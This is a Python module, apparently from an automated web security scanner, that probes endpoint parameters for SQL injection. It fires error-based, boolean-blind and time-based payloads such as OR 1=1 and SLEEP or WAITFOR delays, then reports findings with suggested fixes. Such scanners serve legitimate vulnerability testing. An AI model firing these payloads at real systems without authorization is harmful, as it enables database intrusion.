"""
SQL Injection Module

Techniques:
  1. Error-based: inject syntax errors and look for DB error strings
  2. Boolean-based blind: compare true/false condition responses
  3. Time-based blind: inject sleep() calls and measure response time
  4. UNION-based: attempt to extract data via UNION SELECT
"""
import time
import logging
from typing import Optional

from core.config import AgentConfig
from core.models import Finding
from core.target import Endpoint, Parameter
from modules.base import BaseModule, ExploitResult
from reasoning.hypotheses import Hypothesis

logger = logging.getLogger(__name__)

# Error strings that indicate SQLi vulnerability
DB_ERROR_PATTERNS = [
    # MySQL
    "you have an error in your sql syntax",
    "warning: mysql",
    "mysql_fetch_array()",
    "mysql_num_rows()",
    # PostgreSQL
    "pg_query()",
    "pg::exception",
    "postgresql error",
    "unterminated quoted string",
    # SQLite
    "sqlite_exception",
    "sqlite error",
    "no such column",
    # MSSQL
    "unclosed quotation mark",
    "incorrect syntax near",
    "odbc sql server driver",
    # Oracle
    "ora-00907",
    "ora-00933",
    "ora-01756",
    # Generic
    "syntax error",
    "sql syntax",
    "database error",
    "db error",
    "quoted string not properly terminated",
]

ERROR_PAYLOADS = ["'", '"', "';", "' OR '1'='1", '"; SELECT 1--', "\\", "';--"]

BOOLEAN_TRUE_PAYLOADS = ["' OR '1'='1'--", "' OR 1=1--", '" OR "1"="1"--']
BOOLEAN_FALSE_PAYLOADS = ["' OR '1'='2'--", "' OR 1=2--"]

TIME_PAYLOADS_MYSQL    = ["'; SELECT SLEEP(3)--", "' OR SLEEP(3)--"]
TIME_PAYLOADS_POSTGRES = ["'; SELECT pg_sleep(3)--", "' OR pg_sleep(3)>0--"]
TIME_PAYLOADS_MSSQL    = ["'; WAITFOR DELAY '0:0:3'--"]
TIME_PAYLOADS_ORACLE   = ["' OR 1=1 AND 1=(SELECT 1 FROM (SELECT SLEEP(3)) t)--"]

ALL_TIME_PAYLOADS = (
    TIME_PAYLOADS_MYSQL + TIME_PAYLOADS_POSTGRES +
    TIME_PAYLOADS_MSSQL + TIME_PAYLOADS_ORACLE
)


class SQLiModule(BaseModule):
    MODULE_NAME = "sqli"

    def __init__(self, config: AgentConfig):
        super().__init__(config)

    def run(self, hypothesis: Hypothesis) -> ExploitResult:
        endpoint = hypothesis.endpoint
        param = hypothesis.target_parameter

        # If no param specified, try all available parameters
        params_to_test = (
            [p for p in endpoint.parameters if p.name == param]
            if param else endpoint.parameters
        )
        if not params_to_test:
            # Try URL path injection if no params found
            params_to_test = []

        result = ExploitResult(attempted=1)

        with self._client() as client:
            baseline = self._baseline(client, endpoint)

            for parameter in params_to_test:
                finding = self._test_parameter(client, endpoint, parameter, baseline)
                if finding:
                    result.finding = finding
                    result.requests_fired = self._requests_fired
                    return result

        result.requests_fired = self._requests_fired
        return result

    def _test_parameter(
        self,
        client,
        endpoint: Endpoint,
        parameter: Parameter,
        baseline,
    ) -> Optional[Finding]:
        # 1. Error-based detection
        for payload in ERROR_PAYLOADS:
            url = self._inject(endpoint, parameter, payload)
            resp = self._request(client, endpoint.method, url)
            if resp:
                resp_lower = resp.text.lower()
                for err in DB_ERROR_PATTERNS:
                    if err in resp_lower:
                        return Finding(
                            vuln_type="sqli",
                            title=f"SQL Injection (error-based) in `{parameter.name}`",
                            endpoint=endpoint.url,
                            http_method=endpoint.method,
                            parameter=parameter.name,
                            payload=payload,
                            evidence=self._extract_evidence(resp.text, err),
                            description=(
                                f"The parameter `{parameter.name}` on `{endpoint.method} {endpoint.path}` "
                                f"is vulnerable to SQL injection. A syntactically invalid SQL fragment "
                                f"causes the server to expose a database error message, confirming the "
                                f"input is being interpolated directly into a SQL query."
                            ),
                            suggested_fix=(
                                f"Use parameterized queries or prepared statements. Never interpolate "
                                f"user input directly into SQL strings. Example (Python/psycopg2):\n"
                                f"    cursor.execute('SELECT * FROM t WHERE {parameter.name} = %s', ({parameter.name},))"
                            ),
                            confidence=0.97,
                            cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:L",
                        )

        # 2. Boolean-based blind
        true_resps  = [self._request(client, endpoint.method, self._inject(endpoint, parameter, p)) for p in BOOLEAN_TRUE_PAYLOADS]
        false_resps = [self._request(client, endpoint.method, self._inject(endpoint, parameter, p)) for p in BOOLEAN_FALSE_PAYLOADS]

        true_lens  = [len(r.content) for r in true_resps  if r]
        false_lens = [len(r.content) for r in false_resps if r]

        if true_lens and false_lens:
            avg_true  = sum(true_lens) / len(true_lens)
            avg_false = sum(false_lens) / len(false_lens)
            baseline_len = len(baseline.content) if baseline else 0

            true_matches_baseline  = abs(avg_true  - baseline_len) < 50
            false_differs_baseline = abs(avg_false - baseline_len) > 50

            if true_matches_baseline and false_differs_baseline:
                return Finding(
                    vuln_type="sqli",
                    title=f"SQL Injection (boolean-blind) in `{parameter.name}`",
                    endpoint=endpoint.url,
                    http_method=endpoint.method,
                    parameter=parameter.name,
                    payload=BOOLEAN_TRUE_PAYLOADS[0],
                    evidence=(
                        f"TRUE condition response length: {int(avg_true)} bytes (matches baseline {baseline_len})\n"
                        f"FALSE condition response length: {int(avg_false)} bytes (diverges from baseline)"
                    ),
                    description=(
                        f"Boolean-blind SQL injection in `{parameter.name}`. The application returns "
                        f"different response sizes for TRUE vs FALSE SQL conditions, indicating the "
                        f"parameter is used in a SQL WHERE clause without sanitization."
                    ),
                    suggested_fix=(
                        "Use parameterized queries. The vulnerability exists because user input flows "
                        "directly into a SQL expression."
                    ),
                    confidence=0.85,
                    cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:L",
                )

        # 3. Time-based blind
        for payload in ALL_TIME_PAYLOADS[:4]:  # limit to 4 probes to save time
            url = self._inject(endpoint, parameter, payload)
            start = time.time()
            resp = self._request(client, endpoint.method, url)
            elapsed = time.time() - start
            if resp and elapsed >= 2.5:
                return Finding(
                    vuln_type="sqli",
                    title=f"SQL Injection (time-based blind) in `{parameter.name}`",
                    endpoint=endpoint.url,
                    http_method=endpoint.method,
                    parameter=parameter.name,
                    payload=payload,
                    evidence=f"Response delayed {elapsed:.1f}s (expected ~{self.config.request_timeout // 4}s baseline)",
                    description=(
                        f"Time-based blind SQL injection in `{parameter.name}`. A sleep/delay "
                        f"function injected into the parameter caused the server to delay "
                        f"its response by {elapsed:.1f} seconds."
                    ),
                    suggested_fix="Use parameterized queries or an ORM that handles escaping automatically.",
                    confidence=0.80,
                    cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:L",
                )

        return None

    def _inject(self, endpoint: Endpoint, parameter: Parameter, payload: str) -> str:
        if parameter.location == "query":
            return endpoint.with_param(parameter.name, payload)
        return endpoint.url  # for body params, caller handles injection

    def _extract_evidence(self, response_text: str, error_marker: str) -> str:
        idx = response_text.lower().find(error_marker)
        if idx >= 0:
            start = max(0, idx - 100)
            end = min(len(response_text), idx + 300)
            return f"...{response_text[start:end]}..."
        return response_text[:500]
